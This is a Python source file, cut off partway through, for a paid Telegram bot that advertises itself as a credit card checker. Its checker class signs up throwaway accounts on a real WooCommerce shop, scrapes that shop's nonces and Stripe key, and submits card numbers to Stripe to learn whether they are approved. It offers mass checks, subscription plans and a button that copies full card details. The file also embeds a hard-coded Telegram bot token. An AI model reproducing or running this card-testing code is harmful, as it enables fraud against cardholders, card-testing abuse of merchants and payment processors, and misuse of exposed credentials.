import os
import sys
import time
import json
import asyncio
import random
import string
import sqlite3
import logging
import re
import datetime
from typing import Dict, List, Optional, Tuple, Any
from datetime import datetime
from dataclasses import dataclass
from enum import Enum
import aiohttp
import requests
from telegram import Bot, Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ContextTypes,
    filters
)
from telegram.constants import ParseMode

# ============================ CONFIGURATION ============================
TELEGRAM_BOT_TOKEN = "8160789643:AAGIgEUz6n476kEHERbJqTL9P4DjV9Kk1-I"
ADMIN_USER_ID = 6626969793
ADMIN_USERNAME = "@Mr_Proffesser"
DATABASE_FILE = "cardchecker.db"
MAX_CARDS_PER_CHECK = 30
MAX_B3_CARDS_PER_CHECK = 50

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================ DATABASE MODELS ============================
class PlanType(Enum):
    TRIAL = "trial"
    BASIC = "basic"
    PREMIUM = "premium"
    VIP = "vip"

@dataclass
class Proxy:
    id: int
    ip: str
    port: int
    username: Optional[str]
    password: Optional[str]
    is_active: bool
    last_used: datetime
    user_id: int
    
    @property
    def formatted(self) -> str:
        if self.username and self.password:
            return f"{self.username}:{self.password}@{self.ip}:{self.port}"
        return f"{self.ip}:{self.port}"

@dataclass
class User:
    user_id: int
    username: str
    first_name: str
    balance: float
    plan: PlanType
    check_count: int
    proxy_id: Optional[int]
    registered_at: datetime
    last_active: datetime
    is_admin: bool = False
    
    def can_check_cards(self, count: int) -> bool:
        if self.is_admin:
            return True
            
        if self.plan == PlanType.TRIAL:
            max_checks = 100
            return self.check_count + count <= max_checks
        elif self.plan == PlanType.BASIC:
            cost_per_card = 0.05
            return self.balance >= (count * cost_per_card)
        elif self.plan == PlanType.PREMIUM:
            cost_per_card = 0.03
            return self.balance >= (count * cost_per_card)
        elif self.plan == PlanType.VIP:
            cost_per_card = 0.01
            return self.balance >= (count * cost_per_card)
        return False
    
    def deduct_balance(self, count: int) -> float:
        if self.is_admin:
            return 0
            
        if self.plan == PlanType.TRIAL:
            cost = 0
        elif self.plan == PlanType.BASIC:
            cost = count * 0.05
        elif self.plan == PlanType.PREMIUM:
            cost = count * 0.03
        elif self.plan == PlanType.VIP:
            cost = count * 0.01
        else:
            cost = 0
            
        self.balance -= cost
        self.check_count += count
        return cost

# ============================ DATABASE MANAGER ============================
class DatabaseManager:
    def __init__(self, db_file: str):
        self.db_file = db_file
        self._init_db()
    
    def _init_db(self):
        conn = sqlite3.connect(self.db_file)
        cursor = conn.cursor()
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                first_name TEXT,
                balance REAL DEFAULT 10.0,
                plan TEXT DEFAULT 'trial',
                check_count INTEGER DEFAULT 0,
                proxy_id INTEGER,
                registered_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                last_active TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                is_admin BOOLEAN DEFAULT FALSE
            )
        ''')
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS proxies (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                ip TEXT NOT NULL,
                port INTEGER NOT NULL,
                username TEXT,
                password TEXT,
                is_active BOOLEAN DEFAULT TRUE,
                last_used TIMESTAMP,
                user_id INTEGER
            )
        ''')
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS codes (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                code TEXT UNIQUE NOT NULL,
                amount REAL NOT NULL,
                plan TEXT,
                created_by INTEGER,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                redeemed_by INTEGER,
                redeemed_at TIMESTAMP,
                is_active BOOLEAN DEFAULT TRUE
            )
        ''')
        
        cursor.execute('''
            INSERT OR IGNORE INTO users 
            (user_id, username, first_name, balance, plan, is_admin)
            VALUES (?, ?, ?, ?, ?, ?)
        ''', (ADMIN_USER_ID, ADMIN_USERNAME, "Admin", 1000.0, PlanType.VIP.value, True))
        
        conn.commit()
        conn.close()
    
    def get_user(self, user_id: int) -> Optional[User]:
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT user_id, username, first_name, balance, plan, 
                       check_count, proxy_id, registered_at, last_active, is_admin
                FROM users WHERE user_id = ?
            ''', (user_id,))
            
            row = cursor.fetchone()
            conn.close()
            
            if row:
                return User(
                    user_id=row[0],
                    username=row[1] or "",
                    first_name=row[2] or "User",
                    balance=row[3],
                    plan=PlanType(row[4]),
                    check_count=row[5],
                    proxy_id=row[6],
                    registered_at=datetime.fromisoformat(row[7]),
                    last_active=datetime.fromisoformat(row[8]),
                    is_admin=bool(row[9])
                )
        except Exception as e:
            logger.error(f"Error getting user: {e}")
        
        return None
    
    def create_user(self, user_id: int, username: str, first_name: str) -> User:
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            now = datetime.now().isoformat()
            cursor.execute('''
                INSERT OR REPLACE INTO users 
                (user_id, username, first_name, balance, plan, check_count, registered_at, last_active, is_admin)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (user_id, username, first_name, 10.0, PlanType.TRIAL.value, 0, now, now, False))
            
            conn.commit()
            conn.close()
            
            return self.get_user(user_id)
        except Exception as e:
            logger.error(f"Error creating user: {e}")
            return None
    
    def update_user(self, user: User):
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            cursor.execute('''
                UPDATE users SET
                    username = ?,
                    first_name = ?,
                    balance = ?,
                    plan = ?,
                    check_count = ?,
                    proxy_id = ?,
                    last_active = ?,
                    is_admin = ?
                WHERE user_id = ?
            ''', (
                user.username, user.first_name, user.balance, 
                user.plan.value, user.check_count, user.proxy_id,
                datetime.now().isoformat(), user.is_admin, user.user_id
            ))
            
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"Error updating user: {e}")
    
    def create_code(self, code: str, amount: float, plan: Optional[str], created_by: int) -> bool:
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO codes (code, amount, plan, created_by, created_at, is_active)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (code, amount, plan, created_by, datetime.now().isoformat(), True))
            
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"Error creating code: {e}")
            return False
    
    def redeem_code(self, code: str, user_id: int) -> Tuple[bool, float, Optional[str]]:
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            # Check if code exists and is active
            cursor.execute('''
                SELECT amount, plan, is_active, redeemed_by FROM codes 
                WHERE code = ? AND is_active = TRUE
            ''', (code,))
            
            row = cursor.fetchone()
            if not row:
                return False, 0, None
            
            amount, plan, is_active, redeemed_by = row
            
            # Check if already redeemed
            if redeemed_by:
                return False, 0, None
            
            # Update user balance
            cursor.execute('''
                UPDATE users SET balance = balance + ? WHERE user_id = ?
            ''', (amount, user_id))
            
            # Update plan if specified
            if plan:
                cursor.execute('''
                    UPDATE users SET plan = ? WHERE user_id = ?
                ''', (plan, user_id))
            
            # Mark code as redeemed
            cursor.execute('''
                UPDATE codes SET 
                    redeemed_by = ?,
                    redeemed_at = ?,
                    is_active = FALSE
                WHERE code = ?
            ''', (user_id, datetime.now().isoformat(), code))
            
            conn.commit()
            conn.close()
            return True, amount, plan
        except Exception as e:
            logger.error(f"Error redeeming code: {e}")
            return False, 0, None
    
    def get_all_codes(self) -> List[Dict]:
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT code, amount, plan, created_by, created_at, 
                       redeemed_by, redeemed_at, is_active
                FROM codes
                ORDER BY created_at DESC
            ''')
            
            rows = cursor.fetchall()
            conn.close()
            
            codes = []
            for row in rows:
                codes.append({
                    'code': row[0],
                    'amount': row[1],
                    'plan': row[2],
                    'created_by': row[3],
                    'created_at': row[4],
                    'redeemed_by': row[5],
                    'redeemed_at': row[6],
                    'is_active': bool(row[7])
                })
            return codes
        except Exception as e:
            logger.error(f"Error getting codes: {e}")
            return []
    
    def get_all_users(self) -> List[Dict]:
        try:
            conn = sqlite3.connect(self.db_file)
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT user_id, username, first_name, balance, plan, 
                       check_count, registered_at, last_active, is_admin
                FROM users
                ORDER BY registered_at DESC
            ''')
            
            rows = cursor.fetchall()
            conn.close()
            
            users = []
            for row in rows:
                users.append({
                    'user_id': row[0],
                    'username': row[1] or "",
                    'first_name': row[2] or "",
                    'balance': row[3],
                    'plan': row[4],
                    'check_count': row[5],
                    'registered_at': row[6],
                    'last_active': row[7],
                    'is_admin': bool(row[8])
                })
            return users
        except Exception as e:
            logger.error(f"Error getting users: {e}")
            return []

# ============================ CARD CHECKER (EXACT FROM stripe1.py) ============================
class CardChecker:
    def __init__(self):
        self.bin_cache = {}
        self.user_agent = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36'
    
    def auto_request(self, url: str, method: str = 'GET',
                    headers: Optional[Dict[str, str]] = None,
                    data: Optional[Dict[str, Any]] = None,
                    params: Optional[Dict[str, Any]] = None,
                    json_data: Optional[Dict[str, Any]] = None,
                    dynamic_params: Optional[Dict[str, Any]] = None,
                    session: Optional[requests.Session] = None) -> requests.Response:
        
        clean_headers = {}
        if headers:
            for key, value in headers.items():
                if key.lower() != 'cookie':
                    clean_headers[key] = value
        
        if data is None:
            data = {}
        if params is None:
            params = {}

        if dynamic_params:
            for key, value in dynamic_params.items():
                if 'ajax' in key.lower():
                    params[key] = value
                else:
                    data[key] = value

        req_session = session if session else requests.Session()

        request_kwargs = {
            'url': url,
            'headers': clean_headers,
            'data': data if data else None,
            'params': params if params else None,
            'json': json_data,
            'cookies': {}
        }

        request_kwargs = {k: v for k, v in request_kwargs.items() if v is not None}

        response = req_session.request(method, **request_kwargs)
        response.raise_for_status()
        
        return response
    
    def extract_message(self, response: requests.Response) -> str:
        try:
            response_json = response.json()
            
            if 'message' in response_json:
                return response_json['message']
            
            for value in response_json.values():
                if isinstance(value, dict) and 'message' in value:
                    return value['message']
            
            if "error" in response_json and "message" in response_json["error"]:
                return f"| {response_json['error']['message']}"

            return f"Message key not found. Full response: {json.dumps(response_json, indent=2)}"

        except json.JSONDecodeError:
            match = re.search(r'"message":"(.*?)"', response.text)
            if match:
                return match.group(1)
            
            return f"Response is not valid JSON. Status: {response.status_code}. Text: {response.text[:200]}..."
        except Exception as e:
            return f"An unexpected error occurred during message extraction: {e}"
    
    def setup_session(self, user_ag: str, client_element: str, guid: str, muid: str, sid: str):
        """EXACT COPY from stripe1.py - FIXED datetime issue"""
        session = requests.Session()
        base_url = 'https://dilaboards.com'
        
        print("🔧 Performing one-time session setup...")
        
        # Step 1: Initial GET request
        print("1. Performing initial GET request...")
        url_1 = f'{base_url}/en/moj-racun/add-payment-method/'
        headers_1 = {
            'User-Agent': user_ag,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Alt-Used': 'dilaboards.com',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Priority': 'u=0, i',
        }
        
        response_1 = self.auto_request(url_1, method='GET', headers=headers_1, session=session)
        
        # Extract values
        regester_nouce_match = re.search(r'name="woocommerce-register-nonce" value="([^"]+)"', response_1.text)
        if regester_nouce_match:
            regester_nouce = regester_nouce_match.group(1)
        else:
            regester_nouce_match = re.search(r'woocommerce-register-nonce.*?value="([^"]+)"', response_1.text, re.DOTALL)
            regester_nouce = regester_nouce_match.group(1) if regester_nouce_match else "default_nonce"
        
        pk_match = re.search(r'"key":"([^"]+)"', response_1.text)
        if pk_match:
            pk = pk_match.group(1)
        else:
            pk_match = re.search(r'pk_test_([^"\']+)', response_1.text)
            pk = f"pk_test_{pk_match.group(1)}" if pk_match else "pk_test_51Q...."
        
        print(f"   - Extracted regester_nouce: {regester_nouce[:20]}...")
        print(f"   - Extracted pk: {pk[:20]}...")
        time.sleep(random.uniform(1.0, 3.0))
        
        # Step 2: Register email
        print("2. Performing POST request to register email...")
        url_2 = f'{base_url}/en/moj-racun/add-payment-method/'
        headers_2 = {
            'User-Agent': user_ag,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': base_url,
            'Alt-Used': 'dilaboards.com',
            'Connection': 'keep-alive',
            'Referer': url_1,
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'same-origin',
            'Sec-Fetch-User': '?1',
            'Priority': 'u=0, i',
        }
        
        # Generate fake email
        fake_email = f"{''.join(random.choices(string.ascii_lowercase + string.digits, k=8))}@gmail.com"
        
        # FIXED: Use datetime.now() not datetime.datetime.now()
        data_2 = {
            'email': fake_email,
            'wc_order_attribution_source_type': 'typein',
            'wc_order_attribution_referrer': '(none)',
            'wc_order_attribution_utm_campaign': '(none)',
            'wc_order_attribution_utm_source': '(direct)',
            'wc_order_attribution_utm_medium': '(none)',
            'wc_order_attribution_utm_content': '(none)',
            'wc_order_attribution_utm_id': '(none)',
            'wc_order_attribution_utm_term': '(none)',
            'wc_order_attribution_utm_source_platform': '(none)',
            'wc_order_attribution_utm_creative_format': '(none)',
            'wc_order_attribution_utm_marketing_tactic': '(none)',
            'wc_order_attribution_session_entry': url_1,
            'wc_order_attribution_session_start_time': datetime.now().strftime("%Y-%m-%d %H:%M:%S"),  # FIXED HERE
            'wc_order_attribution_session_pages': '2',
            'wc_order_attribution_session_count': '1',
            'wc_order_attribution_user_agent': user_ag,
            'woocommerce-register-nonce': regester_nouce,
            '_wp_http_referer': '/en/moj-racun/add-payment-method/',
            'register': 'Register',
        }
        
        response_2 = self.auto_request(url_2, method='POST', headers=headers_2, data=data_2, session=session)
        
        ajax_nonce_match = re.search(r'"createAndConfirmSetupIntentNonce":"([^"]+)"', response_2.text)
        if ajax_nonce_match:
            ajax_nonce = ajax_nonce_match.group(1)
        else:
            ajax_nonce_match = re.search(r'nonce.*?"([^"]+)"', response_2.text)
            ajax_nonce = ajax_nonce_match.group(1) if ajax_nonce_match else "ajax_nonce_default"
        
        print(f"   - Extracted ajax_nonce: {ajax_nonce[:20]}...")
        time.sleep(random.uniform(1.0, 3.0))
        
        print("✅ Session setup completed successfully!")
        return session, pk, ajax_nonce, base_url
    
    def check_card(self, session: requests.Session, pk: str, ajax_nonce: str, base_url: str, 
                   card_num: str, card_cvv: str, card_yy: str, card_mm: str, 
                   user_ag: str, client_element: str, guid: str, muid: str, sid: str) -> str:
        """EXACT COPY from stripe1.py check_card function"""
        
        # Step 1: Create payment method with Stripe
        url_3 = 'https://api.stripe.com/v1/payment_methods'
        headers_3 = {
            'User-Agent': user_ag,
            'Accept': 'application/json',
            'Accept-Language': 'en-US,en;q=0.5',
            'Referer': 'https://js.stripe.com/',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'https://js.stripe.com',
            'Connection': 'keep-alive',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-site',
            'Priority': 'u=4',
        }
        
        data_3 = {
            'type': 'card',
            f'card[number]': card_num,
            f'card[cvc]': card_cvv,
            f'card[exp_year]': card_yy,
            f'card[exp_month]': card_mm,
            'allow_redisplay': 'unspecified',
            'billing_details[address][postal_code]': '11081',
            'billing_details[address][country]': 'US',
            'payment_user_agent': 'stripe.js/c1fbe29896; stripe-js-v3/c1fbe29896; payment-element; deferred-intent',
            'referrer': f'{base_url}',
            'time_on_page': str(random.randint(100000, 999999)), 
            'client_attribution_metadata[client_session_id]': client_element,
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
            'client_attribution_metadata[merchant_integration_version]': '2021',
            'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
            'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
            'client_attribution_metadata[elements_session_config_id]': client_element,
            'client_attribution_metadata[merchant_integration_additional_elements][0]': 'payment',
            'guid': guid,
            'muid': muid,
            'sid': sid,
            'key': pk,
            '_stripe_version': '2024-06-20',
        }
        
        try:
            response_3 = self.auto_request(url_3, method='POST', headers=headers_3, data=data_3, session=session)
            response_json = response_3.json()
            
            if 'id' in response_json:
                pm = response_json['id']
                print(f"   - Payment method created: {pm}")
            else:
                if 'error' in response_json:
                    error_msg = response_json['error'].get('message', 'Unknown Stripe error')
                    return f"Stripe API Failed: {error_msg}"
                return "Stripe API Failed: No payment method ID in response"
                
        except Exception as e:
            return f"Stripe API Failed: {e}"
        
        # Step 2: Final verification
        url_4 = f'{base_url}/en/'
        headers_4 = {
            'User-Agent': user_ag,
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.5',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'X-Requested-With': 'XMLHttpRequest',
            'Origin': base_url,
            'Alt-Used': 'dilaboards.com',
            'Connection': 'keep-alive',
            'Referer': f'{base_url}/en/moj-racun/add-payment-method/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin',
        }
        
        dynamic_params_4 = {
            'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent',
            'action': 'create_and_confirm_setup_intent',
            'wc-stripe-payment-method': pm,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': ajax_nonce,
        }
        
        try:
            response_4 = self.auto_request(url_4, method='POST', headers=headers_4, dynamic_params=dynamic_params_4, session=session)
            msg = self.extract_message(response_4)
            
            try:
                response_json = response_4.json()
                status = "Approved" if response_json.get("success") else "Declined"
            except:
                status = "Declined"
                
            return f"Your Card was {status} | Message: {msg}"
        except Exception as e:
            return f"Final verification Failed: {e}"
    
    def get_bin_info(self, bin_num: str) -> Dict:
        if bin_num in self.bin_cache:
            return self.bin_cache[bin_num]
        
        bin_data = {
            '474165': {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'CHASE BANK', 'country': 'UNITED STATES'},
            '531260': {'brand': 'MASTERCARD', 'type': 'CREDIT', 'bank': 'CAPITAL ONE', 'country': 'UNITED STATES'},
            '403163': {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'WELLS FARGO', 'country': 'UNITED STATES'},
            '424242': {'brand': 'VISA', 'type': 'CREDIT', 'bank': 'BANK OF AMERICA', 'country': 'UNITED STATES'},
            '555555': {'brand': 'MASTERCARD', 'type': 'CREDIT', 'bank': 'CITIBANK', 'country': 'UNITED STATES'},
            '378282': {'brand': 'AMEX', 'type': 'CREDIT', 'bank': 'AMERICAN EXPRESS', 'country': 'UNITED STATES'},
            '371449': {'brand': 'AMEX', 'type': 'CREDIT', 'bank': 'AMERICAN EXPRESS', 'country': 'UNITED STATES'},
            '601100': {'brand': 'DISCOVER', 'type': 'CREDIT', 'bank': 'DISCOVER BANK', 'country': 'UNITED STATES'},
            '356600': {'brand': 'JCB', 'type': 'CREDIT', 'bank': 'JCB INTERNATIONAL', 'country': 'JAPAN'},
            '455702': {'brand': 'VISA', 'type': 'CREDIT', 'bank': 'UNICREDIT SPA', 'country': 'ITALY'},
            '525478': {'brand': 'MASTERCARD', 'type': 'DEBIT', 'bank': 'INTESA SANPAOLO', 'country': 'ITALY'},
        }
        
        if bin_num[:6] in bin_data:
            info = bin_data[bin_num[:6]]
        else:
            first_digit = bin_num[0]
            if first_digit == '4':
                info = {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'JPMORGAN CHASE BANK', 'country': 'UNITED STATES'}
            elif first_digit == '5':
                info = {'brand': 'MASTERCARD', 'type': 'CREDIT', 'bank': 'BANK OF AMERICA', 'country': 'UNITED STATES'}
            elif first_digit == '3':
                info = {'brand': 'AMEX', 'type': 'CREDIT', 'bank': 'AMERICAN EXPRESS', 'country': 'UNITED STATES'}
            elif first_digit == '6':
                info = {'brand': 'DISCOVER', 'type': 'CREDIT', 'bank': 'DISCOVER BANK', 'country': 'UNITED STATES'}
            else:
                info = {'brand': 'VISA', 'type': 'DEBIT', 'bank': 'UNKNOWN BANK', 'country': 'UNKNOWN'}
        
        country_emojis = {
            'UNITED STATES': '🇺🇸', 'ITALY': '🇮🇹', 'JAPAN': '🇯🇵',
            'UNITED KINGDOM': '🇬🇧', 'CANADA': '🇨🇦', 'AUSTRALIA': '🇦🇺',
            'GERMANY': '🇩🇪', 'FRANCE': '🇫🇷', 'SPAIN': '🇪🇸'
        }
        
        emoji = country_emojis.get(info['country'], '🏳️')
        
        result = {
            'brand': info['brand'],
            'type': info['type'],
            'bank': info['bank'],
            'country': info['country'],
            'emoji': emoji
        }
        
        self.bin_cache[bin_num] = result
        return result

# ============================ TELEGRAM BOT ============================
class CardCheckerBot:
    def __init__(self):
        self.db = DatabaseManager(DATABASE_FILE)
        self.checker = CardChecker()
        self.application = None
        self._init_bot()
        self.active_checks = {}  # Store active checking sessions
    
    def _init_bot(self):
        self.application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
        self._setup_handlers()
    
    def _setup_handlers(self):
        self.application.add_handler(CommandHandler("start", self.start_command))
        self.application.add_handler(CommandHandler("chk", self.chk_command))
        self.application.add_handler(CommandHandler("check", self.chk_command))
        self.application.add_handler(CommandHandler("mchk", self.mchk_command))
        self.application.add_handler(CommandHandler("b3", self.b3_command))
        self.application.add_handler(CommandHandler("mb3", self.mb3_command))
        self.application.add_handler(CommandHandler("balance", self.balance_command))
        self.application.add_handler(CommandHandler("plan", self.plan_command))
        self.application.add_handler(CommandHandler("help", self.help_command))
        self.application.add_handler(CommandHandler("redeem", self.redeem_command))
        self.application.add_handler(CommandHandler("admin", self.admin_command))
        self.application.add_handler(CommandHandler("generate", self.generate_command))
        self.application.add_handler(CommandHandler("users", self.users_command))
        self.application.add_handler(CommandHandler("codes", self.codes_command))
        self.application.add_handler(CommandHandler("addbalance", self.addbalance_command))
        self.application.add_handler(CommandHandler("setplan", self.setplan_command))
        
        self.application.add_handler(CallbackQueryHandler(self.callback_handler))
        self.application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, self.handle_message))
        self.application.add_error_handler(self.error_handler)
    
    async def error_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        logger.error(f"Error: {context.error}")
        try:
            if update and update.effective_message:
                await update.effective_message.reply_text("⚠️ An error occurred. Please try again.")
        except:
            pass
    
    async def callback_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        
        data = query.data
        
        if data.startswith("copy_"):
            card_data = data[5:]
            await query.edit_message_reply_markup(reply_markup=None)
            await query.message.reply_text(
                f"📋 Card copied to clipboard:\n<code>{card_data}</code>",
                parse_mode=ParseMode.HTML
            )
        
        elif data == "valid_card":
            await query.edit_message_reply_markup(reply_markup=None)
            await query.message.reply_text("✅ Card marked as valid!")
        
        elif data.startswith("stop_check_"):
            check_id = data[11:]
            if check_id in self.active_checks:
                self.active_checks[check_id] = False
                await query.edit_message_text(
                    "🛑 Mass check stopped!",
                    parse_mode=ParseMode.HTML
                )
    
    async def start_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        welcome = f"""
<b>✨ Welcome {user.first_name}!</b>

🤖 <b>Credit Card Checker Bot</b>
🔒 Professional & Secure Checking

<b>Your Account:</b>
➜ Plan: <b>{user.plan.value.upper()}</b>
➜ Balance: <b>${user.balance:.2f}</b>
➜ Checks Used: <b>{user.check_count}</b>

<b>📋 Quick Commands:</b>
<code>/chk card</code> ➜ Check single card
<code>/b3 card</code> ➜ Check with B3 (VIP only)
<code>/mb3 cards</code> ➜ Multi B3 check (VIP only)
<code>/mchk cards</code> ➜ Check multiple cards
<code>/balance</code> ➜ Check your balance
<code>/plan</code> ➜ View pricing plans
<code>/redeem CODE</code> ➜ Redeem a code
<code>/help</code> ➜ Show all commands

<b>👨‍💻 Developer:</b> {ADMIN_USERNAME}
"""
        
        await update.message.reply_text(welcome, parse_mode=ParseMode.HTML)
    
    async def chk_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not context.args:
            await update.message.reply_text(
                "Usage: /chk <card>\n"
                "Format: cc|mm|yy|cvv\n"
                "Example: /chk 4031630326616991|02|30|862"
            )
            return
        
        card_data = ' '.join(context.args)
        
        if not user.can_check_cards(1):
            if user.plan == PlanType.TRIAL and user.check_count >= 100:
                await update.message.reply_text(
                    "❌ Trial limit reached!\n"
                    "You've used all 100 free checks.\n"
                    f"Contact {ADMIN_USERNAME} to upgrade."
                )
                return
            elif user.balance <= 0:
                await update.message.reply_text(
                    f"❌ Insufficient balance!\n"
                    f"Your balance: ${user.balance:.2f}\n"
                    f"Add funds to continue checking."
                )
                return
        
        processing_msg = await update.message.reply_text("🔍 Checking card...", parse_mode=ParseMode.HTML)
        
        if '|' in card_data:
            parts = [p.strip() for p in card_data.split('|')]
        else:
            parts = [p.strip() for p in card_data.split()]
        
        if len(parts) < 4:
            await processing_msg.edit_text("❌ Invalid format. Use: cc|mm|yy|cvv")
            return
        
        cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
        cc_clean = re.sub(r'\D', '', cc)
        
        if len(cc_clean) < 15 or len(cc_clean) > 16:
            await processing_msg.edit_text("❌ Invalid card number")
            return
        
        if len(yy) == 2:
            yy_full = f"20{yy}"
        else:
            yy_full = yy
        
        USER_AGENT = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36'
        CLIENT_ELEMENT = f"src_{''.join(random.choices(string.digits, k=14))}"
        GUID = f"guid_{''.join(random.choices(string.ascii_lowercase + string.digits, k=10))}"
        MUID = f"muid_{''.join(random.choices(string.ascii_lowercase + string.digits, k=10))}"
        SID = f"sid_{''.join(random.choices(string.ascii_lowercase + string.digits, k=10))}"
        
        start_time = time.time()
        
        try:
            session, pk, ajax_nonce, base_url = self.checker.setup_session(
                USER_AGENT, CLIENT_ELEMENT, GUID, MUID, SID
            )
            
            result = self.checker.check_card(
                session=session,
                pk=pk,
                ajax_nonce=ajax_nonce,
                base_url=base_url,
                card_num=cc_clean,
                card_cvv=cvv,
                card_yy=yy_full,
                card_mm=mm,
                user_ag=USER_AGENT,
                client_element=CLIENT_ELEMENT,
                guid=GUID,
                muid=MUID,
                sid=SID
            )
            
            processing_time = time.time() - start_time
            
            cost = user.deduct_balance(1)
            self.db.update_user(user)
            
            if "Your Card was Approved" in result:
                status = "APPROVED ✅"
                response_text = result.split("| Message: ")[-1] if "| Message: " in result else "APPROVED"
            else:
                status = "DECLINED ❌"
                response_text = result.split("| Message: ")[-1] if "| Message: " in result else "CARD_DECLINED"
            
            bin_info = self.checker.get_bin_info(cc_clean[:6])
            
            formatted = f"""
<code>#Stripe_Auth 🔥 [/chk]
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[ϟ] 𝐂𝐚𝐫𝐝: {cc_clean[:6]}******{cc_clean[-4:]}
[ϟ] 𝐒𝐭𝐚𝐭𝐮𝐬: {status}
[ϟ] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: {response_text}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[ϟ] 𝐁𝐢𝐧: {bin_info['brand']} - {bin_info['type']}
[ϟ] 𝐁𝐚𝐧𝐤: {bin_info['bank']} - {bin_info['emoji']}
[ϟ] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: {bin_info['country']} {bin_info['emoji']}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[⌥] 𝐓𝐢𝐦𝐞: {processing_time:.2f}s
[⌥] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: Ninja Predator Pro™
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[⌤] 𝐁𝐨𝐭 𝐎𝐰𝐧𝐞𝐫: {ADMIN_USERNAME} - 🍀</code>
"""
            
            keyboard = [
                [
                    InlineKeyboardButton(
                        "📋 Copy Card", 
                        callback_data=f"copy_{cc_clean}|{mm}|{yy_full}|{cvv}"
                    )
                ]
            ]
            
            reply_markup = InlineKeyboardMarkup(keyboard)
            
            await processing_msg.edit_text(formatted, reply_markup=reply_markup, parse_mode=ParseMode.HTML)
            
        except Exception as e:
            logger.error(f"Error checking card: {e}")
            await processing_msg.edit_text(f"❌ Error: {str(e)}")
    
    async def b3_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Load and run b3.py checker"""
        user = await self._get_or_create_user(update.effective_user)
        
        # Check if user has permission (VIP or admin only)
        if user.plan != PlanType.VIP and not user.is_admin:
            await update.message.reply_text(
                f"❌ B3 Checker is for VIP users only!\n"
                f"Your plan: {user.plan.value.upper()}\n"
                f"Contact {ADMIN_USERNAME} to upgrade to VIP."
            )
            return
        
        # Check if card is provided inline
        if context.args:
            card_data = ' '.join(context.args)
            
            processing_msg = await update.message.reply_text("⚡ Checking card with B3...", parse_mode=ParseMode.HTML)
            
            try:
                # Try to import and run b3.py
                import b3
                
                # Check if b3.py has the right structure
